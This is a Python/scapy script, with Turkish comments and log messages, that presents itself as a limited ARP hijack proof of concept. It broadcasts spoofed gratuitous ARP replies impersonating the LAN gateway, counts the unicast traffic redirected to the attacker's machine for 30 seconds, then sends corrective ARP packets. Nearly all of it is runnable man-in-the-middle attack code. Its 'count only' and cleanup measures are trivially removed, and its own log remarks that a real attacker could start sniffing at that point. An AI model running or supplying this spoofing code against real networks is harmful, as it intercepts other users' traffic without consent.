"""
ARP hijack proof-of-concept (minimum damage):
  1. Send 5 gratuitous ARP packets claiming to be the gateway
  2. Count unicast packets arriving at our MAC for 30 seconds
  3. No payload data is recorded — only counts/protocol/source/destination
  4. Send corrective ARP at the end to restore original gateway MAC
"""
import time, pathlib, subprocess, socket, threading
from collections import Counter
from scapy.all import (
    conf, get_if_list, get_if_hwaddr, sniff, sendp, srp,
    Ether, ARP, IP, TCP, UDP
)

# ── Configure these for your network ──
MY_IP = "192.168.1.200"
MY_MAC = None  # Set to your adapter MAC, or None for auto-detect
GATEWAY_IP = "192.168.1.1"
IFACE_INDEX = 20  # Windows interface index (run Get-NetAdapter to find yours)

LOG = pathlib.Path(__file__).with_name("arp_hijack_proof.log")

def log(msg):
    line = f"[{time.strftime('%H:%M:%S')}] {msg}"
    print(line, flush=True)
    with LOG.open("a", encoding="utf-8") as f:
        f.write(line + "\n")

LOG.write_text(f"=== ARP HIJACK PROOF {time.strftime('%Y-%m-%d %H:%M:%S')} ===\n", encoding="utf-8")
log(f"Attacker MAC/IP: {MY_MAC} / {MY_IP}")
log(f"Hedef gateway (impersonate edecegimiz): {GATEWAY_IP}")

# Assign static IP if not already set
r = subprocess.run(["powershell","-NoProfile","-Command",
    f"(Get-NetIPAddress -InterfaceIndex {IFACE_INDEX} -AddressFamily IPv4).IPAddress"],
    capture_output=True, text=True)
if MY_IP not in r.stdout:
    subprocess.run(["powershell","-NoProfile","-Command",
        f"New-NetIPAddress -InterfaceIndex {IFACE_INDEX} -IPAddress {MY_IP} -PrefixLength 24 -ErrorAction SilentlyContinue"],
        capture_output=True, text=True)
    time.sleep(2)

# Auto-detect MAC if not set
if MY_MAC is None:
    for ifname in get_if_list():
        try:
            m = get_if_hwaddr(ifname)
            if m and "ethernet" in ifname.lower():
                MY_MAC = m.lower().replace("-",":")
                break
        except Exception:
            pass
    if MY_MAC is None:
        MY_MAC = get_if_hwaddr(conf.iface)

target_iface = None
for ifname in get_if_list():
    try:
        if get_if_hwaddr(ifname).lower().replace("-",":") == MY_MAC.lower():
            target_iface = ifname; break
    except Exception:
        pass
if not target_iface:
    target_iface = conf.iface
conf.iface = target_iface
log(f"Interface: {target_iface}")

# Once gercek gateway'in MAC'ini ogren (duzeltme icin lazim)
log("")
log("Gercek gateway MAC'i aliniyor (duzeltme icin kaydedilecek)...")
ans, _ = srp(Ether(dst="ff:ff:ff:ff:ff:ff") /
             ARP(op=1, pdst=GATEWAY_IP, hwsrc=MY_MAC, psrc=MY_IP),
             iface=target_iface, timeout=3, verbose=0)
real_gw_mac = None
for snd, rcv in ans:
    if rcv[ARP].psrc == GATEWAY_IP:
        real_gw_mac = rcv[ARP].hwsrc
        break
if real_gw_mac:
    log(f"  Gercek gateway MAC: {real_gw_mac}")
else:
    log("  UYARI: Gercek gateway MAC bulunamadi! Duzeltme eksik kalir, el ile 'arp -d' gerek.")

# Gratuitous ARP yolla: ben gateway'im
log("")
log(f"=== FAZ 1: Gratuitous ARP yolluyorum (biz = {GATEWAY_IP}) ===")
spoofed_arp = Ether(src=MY_MAC, dst="ff:ff:ff:ff:ff:ff") / ARP(
    op=2,  # ARP reply (gratuitous)
    hwsrc=MY_MAC,
    psrc=GATEWAY_IP,
    hwdst="ff:ff:ff:ff:ff:ff",
    pdst=GATEWAY_IP,
)
for i in range(5):
    sendp(spoofed_arp, iface=target_iface, verbose=0)
    log(f"  Paket #{i+1}: 'ARP reply: {GATEWAY_IP} is at {MY_MAC}' yollandi")
    time.sleep(0.3)

log("")
log("=== FAZ 2: 30 saniye kendi MAC'imize gelen paketleri say ===")
log("  Eger ARP spoof calistiysa, normalde gateway'e gidecek trafik bize gelir")

stats = {
    "total": 0,
    "from_sources": Counter(),
    "to_dsts": Counter(),
    "protocols": Counter(),
    "tcp_ports": Counter(),
    "udp_ports": Counter(),
}

def is_unicast_to_me(p):
    # Sadece benim MAC'ime gelen unicast (broadcast/multicast degil)
    if not p.haslayer(Ether): return False
    dst_mac = p[Ether].dst.lower()
    if dst_mac != MY_MAC.lower(): return False
    # Kendi IP'mizden gelen paketleri gormeyelim
    if p.haslayer(IP) and p[IP].src == MY_IP: return False
    return True

def count_packet(p):
    stats["total"] += 1
    if p.haslayer(IP):
        src = p[IP].src
        dst = p[IP].dst
        stats["from_sources"][src] += 1
        stats["to_dsts"][dst] += 1
        if p.haslayer(TCP):
            stats["protocols"]["TCP"] += 1
            stats["tcp_ports"][p[TCP].dport] += 1
        elif p.haslayer(UDP):
            stats["protocols"]["UDP"] += 1
            stats["udp_ports"][p[UDP].dport] += 1
        else:
            stats["protocols"]["IP-other"] += 1
    elif p.haslayer(ARP):
        stats["protocols"]["ARP"] += 1
    else:
        stats["protocols"]["Other"] += 1

sniff(iface=target_iface, timeout=30, lfilter=is_unicast_to_me,
      prn=count_packet, store=False)

log("")
log(f"  Toplam unicast paket bize geldi: {stats['total']}")
if stats['total'] > 0:
    log("  🔴🔴🔴 ARP SPOOF TAM CALISIYOR 🔴🔴🔴")
    log(f"  Kaynaklar (ilk 10):")
    for src, n in stats["from_sources"].most_common(10):
        log(f"    {src:16s} -> {n} paket")
    log(f"  Hedefler (bizim uzerimizden gitmesi gereken, ilk 10):")
    for dst, n in stats["to_dsts"].most_common(10):
        log(f"    {dst:16s} -> {n} paket")
    log(f"  Protokoller: {dict(stats['protocols'])}")
    if stats["tcp_ports"]:
        log(f"  TCP hedef portlar (ilk 10):")
        for port, n in stats["tcp_ports"].most_common(10):
            log(f"    port {port:5d} -> {n} paket")
    if stats["udp_ports"]:
        log(f"  UDP hedef portlar (ilk 10):")
        for port, n in stats["udp_ports"].most_common(10):
            log(f"    port {port:5d} -> {n} paket")
    log("  NOT: Paketler IcinDekileri kaydedilmedi. Gercek saldirgan burada sniff baslatabilirdi.")
else:
    log("  Kimse bize paket yollamadi. Sebep olabilir:")
    log("    a) DAI acik -> ARP paketimiz dropla(n)di (ayni zamanda port err-disable olabilir)")
    log("    b) Cihazlar statik ARP tablosu kullaniyor")
    log("    c) Cihazlar gateway ile aktif konusmuyor (sessiz dönem)")
    log("    d) ARP paketimiz hedeflere ulasmadi")

# DUZELTME: gercek gateway MAC'ini broadcast'le, ARP cache'leri temizle
log("")
log("=== FAZ 3: TEMIZLIK — gercek gateway MAC'ini duyur ===")
if real_gw_mac:
    cleanup = Ether(src=real_gw_mac, dst="ff:ff:ff:ff:ff:ff") / ARP(
        op=2, hwsrc=real_gw_mac, psrc=GATEWAY_IP,
        hwdst="ff:ff:ff:ff:ff:ff", pdst=GATEWAY_IP,
    )
    for i in range(5):
        sendp(cleanup, iface=target_iface, verbose=0)
        time.sleep(0.3)
    log(f"  5 adet corrective ARP yollandi: {GATEWAY_IP} at {real_gw_mac}")
    log(f"  Cihazlarin ARP cache'i gerceginin MAC'ini otomatik ogrenecektir.")
else:
    log(f"  UYARI: Gercek gateway MAC bilinmedigi icin duzeltme eksik.")
    log(f"  Hostlar birkac dakika icinde kendi ARP cache'lerini zaten yenileyecek (timeout).")

log("")
log(f"=== BITTI === Log: {LOG}")
